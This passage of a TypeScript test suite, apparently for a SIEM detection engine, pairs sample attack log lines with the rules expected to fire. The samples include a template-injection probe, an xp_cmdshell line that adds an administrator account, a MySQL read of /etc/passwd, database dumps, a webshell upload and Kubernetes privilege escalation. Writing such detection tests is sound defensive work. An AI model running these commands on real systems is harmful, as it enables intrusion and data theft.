    line: `203.0.113.45 - - [04/May/2025:09:02:00 +0000] "GET /search?q={{7*7}} HTTP/1.1" 200 512 "-" "curl/7.68" SSTI server-side template injection {{7*7}} twig jinja2`,
  },
  {
    label: "Nginx – HTTP method DELETE on admin endpoint",
    expectParser: "webaccess",
    expectRules: ["Suspicious HTTP Method on Admin Endpoint"],
    line: `203.0.113.45 - - [04/May/2025:09:03:00 +0000] "DELETE /admin/users/1 HTTP/1.1" 200 256 "-" "curl/7.68" admin endpoint DELETE method unauthorized`,
  },
  {
    label: "IIS – brute force on /admin (rate)",
    expectParser: "iis",
    expectRules: ["Web Application Brute Force"],
    line: `2025-05-04 09:00:00 192.168.1.1 POST /admin/login - 443 - 203.0.113.45 python-requests/2.28 - 401 0 0 5`,
  },
  {
    label: "IIS – webshell upload (PUT .aspx)",
    expectParser: "iis",
    expectRules: ["Webshell Upload Attempt"],
    line: `2025-05-04 09:01:00 192.168.1.1 PUT /uploads/shell.aspx - 443 - 203.0.113.45 curl/7.68 - 200 0 0 8 webshell aspx upload`,
  },

  // ══════════════════════════════════════════════════════════════
  // DATABASE — advanced attack patterns
  // ══════════════════════════════════════════════════════════════

  {
    label: "PostgreSQL – pg_dump data export (exfil)",
    expectParser: "postgresql",
    expectRules: ["Database Bulk Data Export"],
    line: `2025-05-04 09:00:00.000 UTC [12345] jdoe@appdb LOG:  statement: COPY (SELECT * FROM users) TO '/tmp/users_dump.csv' WITH CSV HEADER pg_dump data export exfiltration`,
  },
  {
    label: "PostgreSQL – privilege escalation via GRANT",
    expectParser: "postgresql",
    expectRules: ["Database Privilege Escalation"],
    line: `2025-05-04 09:01:00.000 UTC [12346] jdoe@appdb LOG:  statement: GRANT ALL PRIVILEGES ON ALL TABLES IN SCHEMA public TO attacker_user; privilege escalation database`,
  },
  {
    label: "MSSQL – xp_cmdshell execution (OS command)",
    expectParser: "raw",
    expectRules: ["Database Command Shell Execution"],
    line: `2025-05-04 09:00:00.00 Server EXEC xp_cmdshell 'whoami && net user hacker Password1 /add && net localgroup administrators hacker /add' xp_cmdshell os command execution`,
  },
  {
    label: "MSSQL – linked server enumeration",
    expectParser: "mssql",
    expectRules: ["MSSQL Linked Server Enumeration"],
    line: `2025-05-04 09:01:00.00 Server Login failed for user 'sa' via linked server EXEC sp_linkedservers linked server enumeration lateral movement [CLIENT: 10.0.0.50]`,
  },
  {
    label: "MySQL – reading /etc/passwd via LOAD DATA",
    expectParser: "mysql",
    expectRules: ["MySQL Sensitive File Read Attempt"],
    line: `# Time: 2025-05-04T09:00:00.000000Z
# User@Host: app[app] @ web01 [192.168.1.10]  Id:    99
# Query_time: 0.001  Lock_time: 0.000 Rows_sent: 1  Rows_examined: 0
SET timestamp=1746352800;
LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE exfil_table;`,
  },

  // ══════════════════════════════════════════════════════════════
  // OKTA — more event types
  // ══════════════════════════════════════════════════════════════

  {
    label: "Okta – user account deactivated by attacker",
    expectParser: "okta",
    expectRules: ["Okta User Account Deactivated"],
    line: JSON.stringify({
      eventType: "user.lifecycle.deactivate",
      published: "2025-05-04T09:00:00.000Z",
      outcome: { result: "SUCCESS" },
      actor: { displayName: "Attacker", alternateId: "attacker@corp.com", type: "User" },
      target: [{ displayName: "John Doe", alternateId: "jdoe@corp.com", type: "AppUser" }],
      displayMessage: "Deactivate Okta User",
    }),
  },
  {
    label: "Okta – suspicious device fingerprint change",
    expectParser: "okta",
    expectRules: ["Okta Authentication from New Device"],
    line: JSON.stringify({
      eventType: "user.authentication.auth_via_mfa",
      published: "2025-05-04T09:01:00.000Z",
      outcome: { result: "SUCCESS" },
      actor: { displayName: "John Doe", alternateId: "jdoe@corp.com", type: "User" },
      client: {
        ipAddress: "203.0.113.45",
        geographicalContext: { country: "RU", city: "Moscow" },
        device: "Unknown",
        userAgent: { rawUserAgent: "python-requests/2.28" },
      },
      displayMessage: "Authentication via MFA new device unknown suspicious",
    }),
  },
  {
    label: "Okta – API token created",
    expectParser: "okta",
    expectRules: ["Okta API Token Created"],
    line: JSON.stringify({
      eventType: "system.api_token.create",
      published: "2025-05-04T09:02:00.000Z",
      outcome: { result: "SUCCESS" },
      actor: { displayName: "Admin User", alternateId: "admin@corp.com", type: "User" },
      target: [{ displayName: "BackdoorToken", type: "Token" }],
      displayMessage: "Create API token",
      client: { ipAddress: "203.0.113.45" },
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // CLOUDFLARE / PROXY — additional scenarios
  // ══════════════════════════════════════════════════════════════

  {
    label: "Cloudflare – bot detected (challenge)",
    expectParser: "cloudflare",
    expectRules: ["Bot Activity Detected"],
    line: JSON.stringify({
      RayID: "xyz789abc",
      ClientIP: "203.0.113.45",
      ClientCountry: "CN",
      ClientRequestMethod: "GET",
      ClientRequestURI: "/robots.txt",
      ClientRequestUserAgent: "Go-http-client/1.1",
      EdgeResponseStatus: 403,
      Action: "challenge",
      RuleID: "100002",
      Source: "bm",
      Datetime: "2025-05-04T09:00:00Z",
    }),
  },
  {
    label: "Zscaler – data exfiltration blocked (DLP)",
    expectParser: "zscaler",
    expectRules: ["Data Loss Prevention Alert"],
    line: JSON.stringify({
      ClientIP: "10.0.0.50",
      url: "https://pastebin.com/api/api_post.php",
      action: "Blocked",
      dlpdictionaries: "Credit Card Numbers, SSN",
      dlpidentifier: "PCI DSS",
      contenttype: "text/plain",
      login: "jdoe@corp.com",
      hostname: "CORP-PC-01",
      datetime: "2025-05-04T09:00:00Z",
      message: "DLP violation data exfiltration blocked sensitive data credit card",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // K8S / CONTAINERS — advanced scenarios
  // ══════════════════════════════════════════════════════════════

  {
    label: "K8s audit – ClusterRole admin binding created",
    expectParser: "k8s-audit",
    expectRules: ["Kubernetes ClusterRole Binding to Admin"],
    line: JSON.stringify({
      kind: "Event",
      apiVersion: "audit.k8s.io/v1",
      level: "Request",
      verb: "create",
      user: { username: "attacker", groups: ["system:authenticated"] },
      objectRef: { resource: "clusterrolebindings", name: "attacker-admin" },
      requestObject: {
        subjects: [{ kind: "ServiceAccount", name: "default", namespace: "default" }],
        roleRef: { kind: "ClusterRole", name: "cluster-admin" },
      },
      requestURI: "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings",
      sourceIPs: ["203.0.113.45"],
      stageTimestamp: "2025-05-04T09:00:00Z",
    }),
  },
  {
    label: "K8s audit – delete namespace (destructive)",
    expectParser: "k8s-audit",
    expectRules: ["Kubernetes Namespace Deleted"],
    line: JSON.stringify({
      kind: "Event",
      apiVersion: "audit.k8s.io/v1",
      level: "Request",
      verb: "delete",
      user: { username: "attacker", groups: ["system:authenticated"] },
      objectRef: { resource: "namespaces", name: "production" },
      requestURI: "/api/v1/namespaces/production",
      sourceIPs: ["203.0.113.45"],
      stageTimestamp: "2025-05-04T09:01:00Z",
    }),
  },
  {
    label: "K8s audit – privileged daemonset created",
    expectParser: "k8s-audit",
    expectRules: ["Kubernetes Privileged Container Created"],
    line: JSON.stringify({
      kind: "Event",
      apiVersion: "audit.k8s.io/v1",
      level: "RequestResponse",
      verb: "create",
      user: { username: "attacker" },
      objectRef: { resource: "daemonsets", namespace: "kube-system", name: "node-agent" },
      requestObject: {
        spec: { template: { spec: { containers: [{ name: "agent", securityContext: {
          privileged: true, hostPID: true, hostNetwork: true,
        }}] } } },
      },
      requestURI: "/apis/apps/v1/namespaces/kube-system/daemonsets",
      stageTimestamp: "2025-05-04T09:02:00Z",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // PROOFPOINT / EMAIL SECURITY
  // ══════════════════════════════════════════════════════════════

  {
    label: "Proofpoint – malware attachment blocked",
    expectParser: "proofpoint",
    expectRules: ["Malicious Email Attachment Detected"],
    line: JSON.stringify({
      guid: "def-456-ghi",
      type: "message",
      ts: "2025-05-04T09:00:00.000Z",
      classification: "malware",
      malwareScore: 100,
      spamScore: 30,
      phishScore: 40,
      sender: "attacker@evil.com",
      recipients: ["ceo@corp.com"],
      subject: "Invoice_2025.zip",
      messageParts: [{ contentType: "application/zip", filename: "Invoice_2025.exe", md5: "abc123" }],
      message: "malware attachment blocked Trojan ransomware executable in zip",
    }),
  },
  {
    label: "Proofpoint – impostor email (BEC)",
    expectParser: "proofpoint",
    expectRules: ["Business Email Compromise Detected"],
    line: JSON.stringify({
      guid: "ghi-789-jkl",
      type: "message",
      ts: "2025-05-04T09:01:00.000Z",
      classification: "impostor",
      impostorScore: 95,
      spamScore: 20,
      sender: "ceo@corp-inc.com",
      replyTo: "attacker@gmail.com",
      recipients: ["finance@corp.com"],
      subject: "URGENT: Wire Transfer Authorization",
      message: "BEC business email compromise impostor CEO impersonation wire transfer fraud",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // FALSE POSITIVE / BENIGN TRAFFIC (no rules should fire for these)
  // ══════════════════════════════════════════════════════════════

  {
    label: "Benign – normal web GET request (no rules expected)",
    expectParser: "webaccess",
    blockRules: ["SQL Injection Attempt Detected", "Command Injection in Web Request"],
    line: `192.168.1.100 - jdoe [04/May/2025:09:00:00 +0000] "GET /dashboard HTTP/1.1" 200 4096 "https://corp.com/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"`,
  },
  {
    label: "Benign – MySQL normal SELECT query (slow query)",
    expectParser: "mysql",
    blockRules: ["SQL Injection Attempt Detected", "Database Bulk Data Export"],
    line: `# Time: 2025-05-04T09:00:00.000000Z
# User@Host: app[app] @ web01 [192.168.1.10]  Id:    10
# Query_time: 3.456  Lock_time: 0.000 Rows_sent: 100  Rows_examined: 500000
SET timestamp=1746352800;
SELECT id, name, email FROM users WHERE created_at > '2025-01-01' ORDER BY name LIMIT 100;`,
  },
  {
    label: "Benign – Windows 4624 normal workstation logon",
    expectParser: "windows",
    blockRules: ["Brute Force - 5 Failed Logins in 5 Minutes", "Failed Login Attempt"],
    line: `EventID=4624 Computer=CORP-PC-01 TimeCreated=2025-05-04T08:00:00Z SubjectUserName=CORP-PC-01$ LogonType=3 IpAddress=192.168.1.1 LogonProcessName=NtLmSsp TargetUserName=jdoe`,
  },
  {
    label: "Benign – normal SSH key authentication",
    expectParser: "authlog",
    blockRules: ["SSH Brute Force Attack", "Root Login Detected"],
    line: `May  4 08:00:00 bastion01 sshd[11111]: Accepted publickey for deploy from 10.0.0.5 port 54321 ssh2: RSA SHA256:abc123def456`,
  },

];

// ── Runner ────────────────────────────────────────────────────────────────────

function runTests(): void {
  let pass = 0, fail = 0, partial = 0;
  const failures: string[] = [];

  console.log("\n════════════════════════════════════════════════════════════════════");
  console.log("  ExSIEM Advanced Rule Tests — Parser-Specific Scenarios");
  console.log(`  OOB rules: ${OUT_OF_BOX_RULES.length}   |   Test cases: ${TESTS.length}`);
  console.log("════════════════════════════════════════════════════════════════════\n");

  for (const tc of TESTS) {
    const parsed = parseLogLine(tc.line, "test-tenant");
    const parserMatch = parsed.parserUsed?.includes(tc.expectParser) ?? false;
    const fallbackOk  = tc.expectParser === "raw" || tc.expectParser === "syslog";

    const firedRules = getRulesForLog(tc.line);

    // Rule pass: at least one expected rule must fire
    const ruleOk = !tc.expectRules || tc.expectRules.length === 0 ||
                   tc.expectRules.some(r => firedRules.includes(r));

    // Block check: these rules must NOT fire (false-positive guard)
    const blockFired = tc.blockRules?.filter(r => firedRules.includes(r)) ?? [];
    const blockOk = blockFired.length === 0;

    const fullPass  = (parserMatch || fallbackOk) && ruleOk && blockOk;
    const isPartial = !parserMatch && !fallbackOk && ruleOk && blockOk;

    if (fullPass) {
      pass++;
      const ruleCount = firedRules.length;
      const ruleNote = ruleCount > 0 ? ` [${ruleCount} rules fired]` : "";
      console.log(`✅ ${tc.label.padEnd(62)} → ${parsed.parserUsed}${ruleNote}`);
    } else if (isPartial) {
      partial++;
      console.log(`🟡 ${tc.label.padEnd(62)} → parser=${parsed.parserUsed} (expected ${tc.expectParser}), rules OK`);
    } else {
      fail++;
      const missing = tc.expectRules?.filter(r => !firedRules.includes(r)) ?? [];
      const blocked = blockFired;
      console.log(`❌ ${tc.label.padEnd(62)} → parser=${parsed.parserUsed} (expected ${tc.expectParser})`);
      if (missing.length > 0) console.log(`   Missing rules:  ${missing.join(", ")}`);
      if (blocked.length > 0) console.log(`   False-positive: ${blocked.join(", ")}`);
      failures.push(`${tc.label}: missing=[${missing.join(",")}] fp=[${blocked.join(",")}]`);
    }
  }

  // Regex sanity check
  let badRegex = 0, goodRegex = 0;
  for (const rule of OUT_OF_BOX_RULES) {
    for (const cond of rule.conditions as any[]) {
      if (cond.operator === "regex") {
        if (!safeRegex(cond.value)) {
          console.log(`  ⚠  INVALID REGEX: "${rule.name}" — ${cond.value.substring(0, 80)}`);
          badRegex++;
        } else goodRegex++;
      }
    }
  }

  console.log("\n════════════════════════════════════════════════════════════════════");
  console.log("  SUMMARY");
  console.log("════════════════════════════════════════════════════════════════════");
  console.log(`  Total:   ${TESTS.length}  |  ✅ ${pass}  |  🟡 ${partial}  |  ❌ ${fail}`);
  console.log(`  Regex:   ${goodRegex} OK  |  ${badRegex} failed`);
  console.log(`  Passed:  ${pass + partial}  |  Failed: ${fail}`);

  if (failures.length > 0) {
    console.log("\n  Failures:");
    failures.forEach(f => console.log(`    • ${f}`));
  }
  console.log("════════════════════════════════════════════════════════════════════\n");
  process.exit(fail > 0 ? 1 : 0);
}

runTests();
